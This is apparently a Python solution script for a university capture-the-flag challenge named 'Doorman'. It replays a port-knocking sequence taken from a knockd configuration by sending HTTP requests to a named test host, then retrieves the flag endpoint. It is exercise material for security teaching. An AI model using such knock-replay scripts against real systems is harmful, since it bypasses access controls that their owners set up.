#!/usr/bin/env python3
"""
Solution script voor 'Doorman' (Port Knocking via HTTP).

Uit /etc/knockd.conf:
- sequence    = 9001,9002,9003
- seq_timeout = 10s (alle knocks op tijd en in volgorde)
- cmd_timeout = 10s (/flag blijft 10s open na de juiste knock-sequentie)
"""

import requests

BASE_URL = "http://cns-test.idlab.uantwerpen.be:50023"
SEQUENCE = [9001, 9002, 9003]


def solve():
    session = requests.Session()

    for port in SEQUENCE:
        url = f"{BASE_URL}/knock/{port}"
        resp = session.get(url, timeout=5)
        print(f"[*] Knock {port}: HTTP {resp.status_code} -> {resp.text.strip()}")

    flag_resp = session.get(f"{BASE_URL}/flag", timeout=5)
    print(f"\n[+] GET /flag: HTTP {flag_resp.status_code}")
    print(flag_resp.text.strip())


if __name__ == "__main__":
    solve()
